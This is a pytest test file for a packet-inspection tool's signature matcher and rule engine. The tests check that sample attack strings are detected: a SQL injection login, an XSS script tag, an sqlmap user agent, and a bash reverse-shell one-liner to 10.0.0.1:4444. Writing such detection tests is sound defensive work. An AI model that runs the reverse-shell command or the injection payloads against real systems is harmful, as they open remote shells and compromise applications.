import pytest

from dpi.detection.rules import RuleEngine
from dpi.detection.signatures import SignatureMatcher


class TestSignatureMatcher:
    def setup_method(self):
        self.matcher = SignatureMatcher()

    def test_detect_sql_injection(self):
        matches = self.matcher.match("username=admin' OR '1'='1")
        assert any("SQL" in match[0] for match in matches)

    def test_detect_xss(self):
        matches = self.matcher.match('<script>alert("xss")</script>')
        assert any("XSS" in match[0] or "Script" in match[0] for match in matches)

    def test_detect_reverse_shell(self):
        matches = self.matcher.match("/bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        assert any("Shell" in match[0] for match in matches)

    def test_detect_suspicious_user_agent(self):
        matches = self.matcher.match("User-Agent: sqlmap/1.6")
        assert any("User Agent" in match[0] for match in matches)

    def test_clean_and_empty_payloads(self):
        assert self.matcher.match("GET /index.html HTTP/1.1") == []
        assert self.matcher.match("") == []

    def test_custom_signature_is_instance_local(self):
        other = SignatureMatcher()
        self.matcher.add_signature("Test Pattern", "custom_test_pattern", "LOW", "Test")
        assert self.matcher.match("custom_test_pattern")
        assert other.match("custom_test_pattern") == []
        assert len(other.signatures) == len(SignatureMatcher.SIGNATURES)

    def test_invalid_signature_does_not_mutate_matcher(self):
        before = len(self.matcher.signatures)
        with pytest.raises(ValueError):
            self.matcher.add_signature("Bad", "[", "LOW")
        assert len(self.matcher.signatures) == before
        with pytest.raises(ValueError):
            self.matcher.add_signature("Bad", "valid", "NOT_A_SEVERITY")
        assert len(self.matcher.signatures) == before


class TestRuleEngine:
    def test_default_rules_load(self):
        engine = RuleEngine()
        assert len(engine.rules) == 4

    def test_exact_ip_and_port_conditions(self):
        engine = RuleEngine()
        engine.set_rules(
            [
                {
                    "name": "Exact endpoints",
                    "conditions": {"dst_ip": "10.0.0.99", "dst_port": "4444"},
                }
            ]
        )
        assert engine.evaluate({"dst_ip": "110.0.0.990", "dst_port": "4444"}) == []
        assert engine.evaluate({"dst_ip": "10.0.0.99", "dst_port": "14444"}) == []
        assert len(engine.evaluate({"dst_ip": "10.0.0.99", "dst_port": "4444"})) == 1

    def test_text_conditions_can_still_use_contains(self):
        engine = RuleEngine()
        engine.set_rules([{"name": "Password", "conditions": {"details": "PASS"}}])
        assert len(engine.evaluate({"details": "Command: PASS ***"})) == 1

    def test_numeric_threshold(self):
        engine = RuleEngine()
        assert engine.evaluate({"protocol": "DNS", "payload_length": 99}) == []
        assert len(engine.evaluate({"protocol": "DNS", "payload_length": 100})) == 1

    def test_invalid_rules_are_rejected(self):
        engine = RuleEngine()
        with pytest.raises(ValueError):
            engine.set_rules([{"name": "Bad", "conditions": {}}])
        with pytest.raises(ValueError):
            engine.set_rules(
                [
                    {
                        "name": "Bad regex",
                        "conditions": {"payload": {"regex": "["}},
                    }
                ]
            )
        with pytest.raises(ValueError):
            engine.set_rules(
                [
                    {
                        "name": "Bad action",
                        "action": "drop",
                        "conditions": {"protocol": "DNS"},
                    }
                ]
            )
